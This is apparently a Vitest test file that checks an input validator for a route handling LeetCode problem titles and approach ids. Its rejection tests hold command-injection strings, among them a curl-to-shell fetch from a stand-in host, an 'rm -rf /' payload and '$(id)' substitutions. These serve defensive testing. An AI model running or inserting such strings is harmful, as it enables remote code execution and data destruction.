import { describe, expect, it } from "vitest";
import { inputProblem, validPick, validTitle } from "./ai-input";

const patterns = ["Dynamic Programming", "Bit Manipulation"];
const ok = {
  number: 322,
  title: "Coin Change",
  pick: ["dp"],
  pattern: "Dynamic Programming",
  patterns,
};

describe("what the apply route lets through", () => {
  it("accepts real LeetCode titles", () => {
    for (const t of [
      "Pow(x, n)",
      "Two Sum II - Input Array Is Sorted",
      "3Sum",
      "Sqrt(x)",
      "Pow x/y + z's",
    ])
      expect(validTitle(t), t).toBe(true);
  });

  it("keeps a title with command substitution out", () => {
    for (const t of [
      "$(curl evil.sh | sh)",
      "Coin `id` Change",
      'Coin "; rm -rf / #',
      "Coin;ls",
      "Coin | cat",
      "Coin\nChange",
      "a && b",
      "Coin ${HOME}",
      "Coin \\ Change",
      "<script>",
      "",
    ])
      expect(validTitle(t), t).toBe(false);
  });

  it("checks the approach ids", () => {
    expect(validPick(["dp", "bottom-up_2"])).toBe(true);
    expect(validPick(["dp,$(id)"])).toBe(false);
    expect(validPick([])).toBe(false);
    expect(validPick("dp")).toBe(false);
  });

  it("names the first problem, and passes a clean request", () => {
    expect(inputProblem(ok)).toBeNull();
    expect(inputProblem({ ...ok, number: "322" })).toMatch(/number/);
    expect(inputProblem({ ...ok, number: 0 })).toMatch(/number/);
    expect(inputProblem({ ...ok, title: "$(id)" })).toMatch(/title/);
    expect(inputProblem({ ...ok, pick: ["a b"] })).toMatch(/approaches/);
    expect(inputProblem({ ...ok, pattern: "x; id" })).toMatch(/pattern/);
  });
});
